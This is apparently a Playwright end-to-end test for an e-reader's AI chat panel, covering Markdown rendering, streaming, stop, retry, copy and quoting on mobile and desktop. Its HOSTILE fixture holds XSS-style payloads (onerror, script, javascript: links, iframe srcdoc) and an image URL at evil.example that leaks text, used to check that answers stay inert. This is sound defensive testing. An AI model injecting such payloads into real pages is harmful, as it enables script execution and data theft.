// AI 对话 (Markdown 渲染 + App 对话界面) 的浏览器端到端。模型接口由页面内的 fetch 替身逐段吐出, 不联网。
//   App:  LIGHTREAD_UI=mobile npx vite --port 5181 --strictPort  然后  E2E_MOBILE=1 E2E_BASE=http://localhost:5181 node scripts/e2e-chat.mjs
//   桌面: npx vite --port 5180 --strictPort                       然后  E2E_BASE=http://localhost:5180 node scripts/e2e-chat.mjs
// App 检查: 未接入 AI 的引导 → 欢迎页与推荐问题 → 流式回答 (表格 / 代码 / 列表) 在 360 / 393 / 430 宽、浅色 / 深色下不撑破页面
// → 停止 → 重新回答 → 复制 → 往上翻停止跟随与「回到最新」→ 出错与重试 → 敌意内容不执行 → 划词「AI 解读」带引用 → 清空。
// 桌面只检查对话气泡里的 Markdown 与敌意内容。截图在 E2E_OUT (默认 ~/.local/state/lightread-chat-ui/shots)。
import assert from 'node:assert/strict'
import { chromium } from 'playwright'
import { mkdir } from 'node:fs/promises'
import { homedir } from 'node:os'

const mobile = process.env.E2E_MOBILE === '1'
const base = process.env.E2E_BASE || 'http://localhost:5173'
const out = process.env.E2E_OUT || `${homedir()}/.local/state/lightread-chat-ui/shots`
await mkdir(out, { recursive: true })
const tag = mobile ? 'app' : 'desktop'

const browser = await chromium.launch()
const ctx = await browser.newContext({
  ...(mobile ? { viewport: { width: 393, height: 852 }, hasTouch: true, isMobile: true, deviceScaleFactor: 2 } : { viewport: { width: 1280, height: 860 } }),
  locale: 'zh-CN', reducedMotion: 'reduce', serviceWorkers: 'block',
})
await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: base })
await ctx.addInitScript(() => {
  localStorage.setItem('lightread-language', 'zh')
  if (!localStorage.getItem('lightread-settings')) {
    // 自定义通道但没填地址: 先是「未接入」状态
    localStorage.setItem('lightread-settings', JSON.stringify({ version: 18, language: 'zh', ttsEngine: 'system', aiProvider: 'custom', aiBaseUrl: '', aiModel: '' }))
  }
  // 模型接口替身: window.__qa.replies 依次取回答, 每段间隔 delay 毫秒; 支持中途取消
  const qa = window.__qa = { replies: [], requests: [], delay: 30, aborted: 0 }
  const realFetch = window.fetch.bind(window)
  window.fetch = async (input, init = {}) => {
    const url = String(input?.url ?? input)
    if (!decodeURIComponent(url).includes('qa-ai.test')) return realFetch(input, init)
    qa.requests.push(JSON.parse(init.body))
    const spec = qa.replies.shift() ?? { text: '好的。' }
    if (spec.status) {
      return new Response(JSON.stringify({ error: { message: spec.message ?? 'QA failure' } }), { status: spec.status, headers: { 'content-type': 'application/json' } })
    }
    const size = spec.size ?? 8
    const chunks = []
    for (let i = 0; i < spec.text.length; i += size) chunks.push(spec.text.slice(i, i + size))
    const enc = new TextEncoder()
    let controller
    const stream = new ReadableStream({
      async start(c) {
        controller = c
        for (const piece of chunks) {
          if (init.signal?.aborted) return
          c.enqueue(enc.encode(`data: ${JSON.stringify({ choices: [{ delta: { content: piece } }] })}\n\n`))
          await new Promise(r => setTimeout(r, spec.delay ?? qa.delay))
        }
        if (init.signal?.aborted) return
        c.enqueue(enc.encode('data: [DONE]\n\n'))
        c.close()
      },
    })
    init.signal?.addEventListener('abort', () => {
      qa.aborted++
      try { controller.error(new DOMException('aborted', 'AbortError')) } catch { /* 已结束 */ }
    })
    return new Response(stream, { status: 200, headers: { 'content-type': 'text/event-stream' } })
  }
})

const RICH = [
  '## 正义的三种说法', '',
  '**色拉叙马霍斯**认为正义是*强者的利益*，~~并非~~苏格拉底并不同意。', '',
  '1. 克法洛斯：说真话、欠债还钱',
  '2. 玻勒马霍斯：助友损敌',
  '   - 苏格拉底的反驳：伤害人只会让人变坏',
  '3. 色拉叙马霍斯：强者的利益', '',
  '| 人物 | 主张 | 苏格拉底的回应 |',
  '|:--|:--|:--|',
  '| 克法洛斯 | 说真话、还债 | 把武器还给发疯的朋友并不正义 |',
  '| 玻勒马霍斯 | 助友损敌 | 正义的人不会伤害任何人 |',
  '| 色拉叙马霍斯 | 强者的利益 | 统治者也会弄错什么对自己有利 |', '',
  '> 正义是灵魂的德性。', '',
  '用一段代码表示这个推理：', '',
  '```python',
  'def is_just(ruler, law):',
  '    return law.benefits(ruler) and ruler.never_errs  # 苏格拉底指出 never_errs 不成立，所以这条定义站不住脚',
  '```', '',
  '- [x] 读完第一卷',
  '- [ ] 读第二卷', '',
  '参考：[理想国](https://zh.wikipedia.org/wiki/理想国)',
].join('\n')
const LONG = Array.from({ length: 40 }, (_, i) => `${i + 1}. 第 ${i + 1} 点：苏格拉底继续追问，什么样的生活才是值得过的生活。`).join('\n')
const HOSTILE = [
  '看这里 <img src=x onerror="window.__pwned=1"> 和 <script>window.__pwned=2</script>',
  '', '[点我](javascript:window.__pwned=3) <a href="javascript:window.__pwned=4">也点我</a>',
  '', '<iframe srcdoc="<script>parent.__pwned=5</script>"></iframe>', '', '![追踪](https://evil.example/p.png?q=正文)',
].join('\n')

const p = await ctx.newPage()
p.setDefaultTimeout(15000)
const errors = []
p.on('pageerror', e => errors.push(e.message))
const step = async (name, fn) => {
  process.stdout.write(`- ${name} … `)
  try {
    await fn()
  } catch (e) {
    await p.screenshot({ path: `${out}/${tag}-failed.png` }).catch(() => {})
    console.log('FAILED; page errors:', errors)
    throw e
  }
  console.log('ok')
}
const shot = name => p.screenshot({ path: `${out}/${tag}-${name}.png` })
const setSetting = (key, value) => p.evaluate(([k, v]) => { document.querySelector('#app').__vue_app__.config.globalProperties.$pinia._s.get('settings')[k] = v }, [key, value])
const reply = spec => p.evaluate(s => window.__qa.replies.push(s), spec)
const qa = () => p.evaluate(() => ({ requests: window.__qa.requests, aborted: window.__qa.aborted, pwned: window.__pwned }))
const doubleTap = async (x, y) => { await p.touchscreen.tap(x, y); await p.touchscreen.tap(x, y) }
const chat = () => p.locator(mobile ? '.aichat' : '.panel')
const answers = () => p.locator(mobile ? '.aichat-answer' : '.ai-msg.assistant')
const lastAnswer = () => answers().last()
const waitIdle = () => p.waitForFunction(m => {
  if (!m) return !document.querySelector('.ai-cursor')
  return !document.querySelector('.aichat-answer.streaming')
}, mobile)

/** 打开 AI 面板 (顶栏按钮); 手机上先双击呼出菜单 */
const openFromToolbar = async () => {
  if (mobile) {
    if (await p.locator('.bar.top.hidden').count()) await doubleTap(196, 425)
  } else if (await p.locator('.bar.top.hidden').count()) {
    await p.mouse.move(640, 2)
    await p.waitForTimeout(300)
  }
  await p.locator('.bar.top button[title="AI 助手"]').click()
  await chat().waitFor()
}
const closePanel = () => p.locator('.reader-panel-close').click()

/** 页面没有横向溢出; 对话列表自己也不横向滚动 (宽内容在代码块 / 表格里各自滚) */
async function assertNoOverflow(label) {
  const m = await p.evaluate(() => {
    const list = document.querySelector('.aichat-list') ?? document.querySelector('.ai-list')
    const panel = document.querySelector('aside.panel')
    const r = panel.getBoundingClientRect()
    const small = [...document.querySelectorAll('aside.panel button')].filter(b => b.offsetParent && !b.closest('.chat-md'))
      .map(b => ({ name: b.getAttribute('aria-label') || b.textContent.trim(), w: b.getBoundingClientRect().width, h: b.getBoundingClientRect().height }))
      .filter(b => b.w < 44 || b.h < 44)
    return {
      doc: document.documentElement.scrollWidth, vw: window.innerWidth,
      list: list ? list.scrollWidth - list.clientWidth : 0,
      panelLeft: r.left, panelRight: r.right,
      small,
      pre: [...document.querySelectorAll('.chat-md pre')].map(x => ({ sw: x.scrollWidth, cw: x.clientWidth, right: x.getBoundingClientRect().right })),
      table: [...document.querySelectorAll('.chat-md .chat-md-table')].map(x => ({ right: x.getBoundingClientRect().right })),
    }
  })
  assert.ok(m.doc <= m.vw, `${label}: page scrolls sideways ${m.doc} > ${m.vw}`)
  assert.ok(m.list <= 1, `${label}: chat list scrolls sideways by ${m.list}`)
  assert.ok(m.panelLeft >= 0 && m.panelRight <= m.vw + 0.5, `${label}: panel off screen ${m.panelLeft}..${m.panelRight}`)
  for (const x of [...m.pre, ...m.table]) assert.ok(x.right <= m.panelRight + 0.5, `${label}: wide block sticks out of the panel`)
  if (mobile) assert.deepEqual(m.small, [], `${label}: touch targets under 44px`)
  return m
}

try {
  await step('import a book and open it', async () => {
    await p.goto(base + '/#/library')
    const para = Array.from({ length: 12 }, (_, i) => `第${i + 1}段：苏格拉底与色拉叙马霍斯讨论什么是正义，强者的利益是否就是正义。这是第${i + 1}段的第二句。`).join('\n\n')
    await p.setInputFiles('input[type=file][multiple]', { name: '理想国对话验收.txt', mimeType: 'text/plain', buffer: Buffer.from('第一卷 正义\n\n' + para) })
    await p.locator('.book-card').filter({ hasText: '理想国对话验收' }).click()
    await p.waitForFunction(() => document.querySelector('foliate-view')?.renderer?.getContents?.()[0]?.doc?.querySelectorAll('p').length > 5)
    await p.waitForTimeout(600)
  })

  if (mobile) {
    await step('entry 1 (toolbar) while AI is not set up: guide with a way into AI settings', async () => {
      await openFromToolbar()
      await chat().getByText('3 步接入免费 AI').waitFor()
      await shot('setup')
      await chat().getByRole('button', { name: '去设置', exact: true }).click()
      await p.waitForURL(/#\/settings\?page=ai/)
      await p.goBack()
      await p.waitForFunction(() => document.querySelector('foliate-view')?.renderer?.getContents?.().length)
      await setSetting('aiBaseUrl', 'https://qa-ai.test/v1')
      await setSetting('aiModel', 'qa-model')
      await p.waitForTimeout(400)
    })

    await step('welcome state with suggested questions', async () => {
      await openFromToolbar()
      await chat().getByText('关于这本书，想问点什么？').waitFor()
      assert.equal(await chat().locator('.aichat-suggest button').count(), 4)
      await shot('welcome')
    })

    await step('suggestion tap streams a Markdown answer with table, code and lists', async () => {
      await reply({ text: RICH, size: 6, delay: 40 })
      await chat().locator('.aichat-suggest button').first().click()
      await chat().locator('.aichat-user .aichat-bubble', { hasText: '这一章主要讲了什么？' }).waitFor()
      // 流式中: 打字指示 + 停止键
      await chat().locator('.aichat-typing').waitFor()
      await chat().getByRole('button', { name: '停止回答' }).waitFor()
      await p.waitForFunction(() => document.querySelector('.aichat-answer .chat-md li'))
      await shot('streaming')
      await waitIdle()
      const a = lastAnswer()
      assert.equal(await a.locator('h2').textContent(), '正义的三种说法')
      assert.equal(await a.locator('table tbody tr').count(), 3)
      assert.equal(await a.locator('.chat-md-code-head span').first().textContent(), 'python')
      assert.equal(await a.locator('ol > li').count(), 3)
      assert.equal(await a.locator('ol > li ul > li').count(), 1)
      assert.equal(await a.locator('li.chat-md-task input[type=checkbox]').count(), 2)
      assert.equal(await a.locator('blockquote').count(), 1)
      assert.equal(await a.locator('a[href^="https://zh.wikipedia.org/"]').count(), 1)
      assert.equal(await a.locator('strong', { hasText: '色拉叙马霍斯' }).count(), 1)
      // 回答文字可以长按选中复制
      assert.equal(await a.locator('.chat-md').evaluate(el => getComputedStyle(el).userSelect), 'text')
      const req = (await qa()).requests.at(-1)
      assert.equal(req.messages[0].role, 'system')
      assert.match(req.messages[0].content, /Markdown/)
      assert.equal(req.messages.at(-1).content, '这一章主要讲了什么？')
      await shot('answer')
    })

    await step('AI answer size changes at all three settings without changing the book', async () => {
      const size = () => lastAnswer().locator('.chat-md').evaluate(el => parseFloat(getComputedStyle(el).fontSize))
      const font = () => p.evaluate(() => document.querySelector('#app').__vue_app__.config.globalProperties.$pinia._s.get('settings').readerPrefs.fontSize)
      const bookFont = await font()
      const sizes = []
      for (const [label, token] of [['小', '--fs-body'], ['中', '--fs-subtitle'], ['大', '--fs-title']]) {
        await chat().locator('.ai-font-picker').getByRole('button', { name: label, exact: true }).click()
        await p.waitForFunction(token => {
          const style = getComputedStyle(document.querySelector('.aichat-answer .chat-md'))
          return style.fontSize === style.getPropertyValue(token).trim()
        }, token)
        sizes.push(await size())
      }
      assert.ok(sizes[0] < sizes[1] && sizes[1] < sizes[2], JSON.stringify(sizes))
      assert.equal(await font(), bookFont)
      await chat().locator('.ai-font-picker').getByRole('button', { name: '中', exact: true }).click()
    })
    for (const theme of ['light', 'dark']) {
      await step(`${theme}: no horizontal overflow at 360 / 393 / 430 px`, async () => {
        await setSetting('appearance', theme)
        for (const width of [360, 393, 430]) {
          await p.setViewportSize({ width, height: 800 })
          await p.waitForTimeout(250)
          const m = await assertNoOverflow(`${theme} ${width}`)
          assert.ok(m.pre[0].sw > m.pre[0].cw, 'long code line scrolls inside the code block')
          await lastAnswer().locator('table').scrollIntoViewIfNeeded()
          await shot(`answer-table-${theme}-${width}`)
          await lastAnswer().locator('.chat-md-code').scrollIntoViewIfNeeded()
          await shot(`answer-code-${theme}-${width}`)
        }
        await p.setViewportSize({ width: 393, height: 852 })
      })
    }
    await setSetting('appearance', 'light')

    await step('copy the answer and a code block', async () => {
      await lastAnswer().getByRole('button', { name: '复制', exact: true }).click()
      await p.getByText('已复制', { exact: true }).waitFor()
      const copied = await p.evaluate(() => navigator.clipboard.readText())
      // 复制成纯文本 (services/chatMarkdown.ts 的 chatPlainText): 不带 Markdown 记号, 表格按制表符分列
      assert.equal(copied.split('\n')[0], '正义的三种说法')
      assert.ok(!/\*\*|^#|\|:--|```/m.test(copied), copied)
      assert.ok(copied.includes('色拉叙马霍斯认为正义是强者的利益'), copied)
      assert.ok(copied.includes('人物\t主张\t苏格拉底的回应'), copied)
      await lastAnswer().getByRole('button', { name: '复制代码' }).click()
      await p.waitForFunction(() => navigator.clipboard.readText().then(t => t.startsWith('def is_just')))
    })

    await step('regenerate replaces the last answer with a new request', async () => {
      const before = (await qa()).requests.length
      await reply({ text: '换一种说法：**正义**就是各司其职。' })
      await lastAnswer().getByRole('button', { name: '重新回答' }).click()
      await waitIdle()
      assert.equal((await qa()).requests.length, before + 1)
      assert.equal(await answers().count(), 1)
      assert.equal(await lastAnswer().locator('strong').textContent(), '正义')
      // 历史里不带被替换掉的回答
      assert.equal((await qa()).requests.at(-1).messages.filter(m => m.role === 'assistant').length, 0)
    })

    await step('scrolling up stops following; jump to latest resumes', async () => {
      await reply({ text: LONG, size: 10, delay: 50 })
      await chat().locator('textarea').fill('列出四十个要点')
      await chat().getByRole('button', { name: '发送', exact: true }).click()
      await p.waitForFunction(() => {
        const el = document.querySelector('.aichat-list')
        return document.querySelector('.aichat-answer.streaming') && el.scrollHeight > el.clientHeight + 300
      })
      const list = chat().locator('.aichat-list')
      // 跟着回答到底
      assert.ok(await list.evaluate(el => el.scrollHeight - el.scrollTop - el.clientHeight < 60))
      await list.evaluate(el => { el.scrollTop = 0; el.dispatchEvent(new Event('scroll')) })
      await p.waitForTimeout(400)
      assert.ok(await list.evaluate(el => el.scrollTop < 40), 'stays where the reader scrolled to while the answer grows')
      const jump = chat().getByRole('button', { name: '回到最新' })
      await jump.waitFor()
      await shot('scrolled-away')
      await jump.click()
      await p.waitForTimeout(300)
      assert.ok(await list.evaluate(el => el.scrollHeight - el.scrollTop - el.clientHeight < 60), 'back at the bottom')
      await waitIdle()
      assert.ok(await list.evaluate(el => el.scrollHeight - el.scrollTop - el.clientHeight < 60), 'kept following to the end')
      assert.equal(await jump.count(), 0)
    })

    await step('stop mid-stream keeps the partial answer and cancels the request', async () => {
      await reply({ text: LONG, size: 4, delay: 80 })
      await chat().locator('textarea').fill('再列一遍')
      await chat().locator('textarea').press('Enter')
      await p.waitForFunction(() => document.querySelectorAll('.aichat-answer.streaming li').length > 1)
      const aborted = (await qa()).aborted
      await chat().getByRole('button', { name: '停止回答' }).click()
      await chat().locator('.aichat-answer.stopped').waitFor()
      await chat().getByText('已停止', { exact: true }).waitFor()
      const n = await lastAnswer().locator('li').count()
      assert.ok(n >= 1 && n < 40, `partial answer kept (${n} items)`)
      assert.equal((await qa()).aborted, aborted + 1)
      await p.waitForTimeout(500)
      assert.equal(await lastAnswer().locator('li').count(), n, 'nothing more arrives after stop')
      await chat().getByRole('button', { name: '发送', exact: true }).waitFor()
      await shot('stopped')
    })

    await step('request error offers retry and AI settings; retry recovers', async () => {
      await reply({ status: 500, message: 'QA upstream down' })
      await chat().locator('textarea').fill('会出错的问题')
      await chat().getByRole('button', { name: '发送', exact: true }).click()
      const err = chat().locator('.aichat-error')
      await err.waitFor()
      await err.getByText('没能获得回答，请重试').waitFor()
      await err.getByText(/QA upstream down/).waitFor()
      await err.getByRole('button', { name: 'AI 设置' }).waitFor()
      await shot('error')
      await reply({ text: '这次成功了。' })
      await err.getByRole('button', { name: '重试' }).click()
      await waitIdle()
      assert.equal(await lastAnswer().textContent().then(t => t.includes('这次成功了')), true)
      assert.equal(await chat().locator('.aichat-error').count(), 0)
    })

    await step('hostile HTML in an answer stays text and never runs', async () => {
      await reply({ text: HOSTILE })
      await chat().locator('textarea').fill('回显 HTML')
      await chat().getByRole('button', { name: '发送', exact: true }).click()
      await waitIdle()
      const a = lastAnswer()
      assert.equal(await a.locator('img, script, iframe').count(), 0)
      assert.equal(await a.locator('a[href^="javascript"]').count(), 0)
      await a.getByText('<img src=x onerror="window.__pwned=1">', { exact: false }).waitFor()
      await a.getByText('点我', { exact: true }).click()
      await p.waitForTimeout(300)
      assert.equal((await qa()).pwned, undefined)
      await shot('hostile')
    })

    await step('conversation survives closing and reopening the panel', async () => {
      const n = await answers().count()
      await closePanel()
      await openFromToolbar()
      assert.equal(await answers().count(), n)
    })

    await step('clear asks for confirmation, then shows the welcome state', async () => {
      await chat().getByRole('button', { name: '清空对话' }).click()
      await p.getByText('清空后这次对话就没有了。').waitFor()
      await shot('clear-confirm')
      await p.locator('.confirm-accept', { hasText: '清空对话' }).click()
      await chat().getByText('关于这本书，想问点什么？').waitFor()
      assert.equal(await answers().count(), 0)
      await closePanel()
    })

    await step('entry 2 (selection toolbar "AI 解读"): quoted passage above a short question', async () => {
      await reply({ text: '这段在说：**正义**与强者的利益之间的关系。' })
      await p.evaluate(() => {
        const { doc } = document.querySelector('foliate-view').renderer.getContents()[0]
        const para = [...doc.querySelectorAll('p')].filter(x => x.textContent.trim())[2]
        const text = [...para.childNodes].find(x => x.nodeType === 3)
        const sel = doc.getSelection()
        sel.removeAllRanges()
        const r = doc.createRange()
        r.setStart(text, 0); r.setEnd(text, 20)
        sel.addRange(r)
        doc.dispatchEvent(new MouseEvent('mouseup', { bubbles: true }))
      })
      await p.locator('.highlight-bar').getByRole('button', { name: 'AI 解读' }).click()
      await chat().locator('.aichat-quote').waitFor()
      const quote = await chat().locator('.aichat-quote span').textContent()
      assert.ok(quote.includes('苏格拉底'), quote)
      assert.equal(await chat().locator('.aichat-user .aichat-bubble').textContent(), '解读这段文字')
      await waitIdle()
      const sent = (await qa()).requests.at(-1).messages.at(-1).content
      assert.ok(sent.includes(quote), 'the full passage goes to the model')
      await shot('explain-quote')
    })
  } else {
    await step('desktop reader chat renders Markdown inside the bubble', async () => {
      await setSetting('aiBaseUrl', 'https://qa-ai.test/v1')
      await setSetting('aiModel', 'qa-model')
      await openFromToolbar()
      await reply({ text: RICH })
      await p.locator('.ai-input-row input').fill('讲讲正义')
      await p.locator('.ai-input-row input').press('Enter')
      await waitIdle()
      const a = lastAnswer()
      assert.equal(await a.locator('table tbody tr').count(), 3)
      assert.equal(await a.locator('pre code').count(), 1)
      assert.equal(await a.locator('ol > li').count(), 3)
      await assertNoOverflow('desktop')
      await shot('answer')
    })
    await step('desktop: hostile HTML stays text', async () => {
      await reply({ text: HOSTILE })
      await p.locator('.ai-input-row input').fill('回显 HTML')
      await p.locator('.ai-input-row input').press('Enter')
      await waitIdle()
      assert.equal(await lastAnswer().locator('img, script, iframe, a[href^="javascript"]').count(), 0)
      assert.equal((await qa()).pwned, undefined)
      await setSetting('appearance', 'dark')
      await p.waitForTimeout(200)
      await shot('hostile-dark')
    })
  }

  assert.deepEqual(errors, [], 'no page errors')
  console.log(`\nall passed; screenshots in ${out}`)
} finally {
  await browser.close()
}
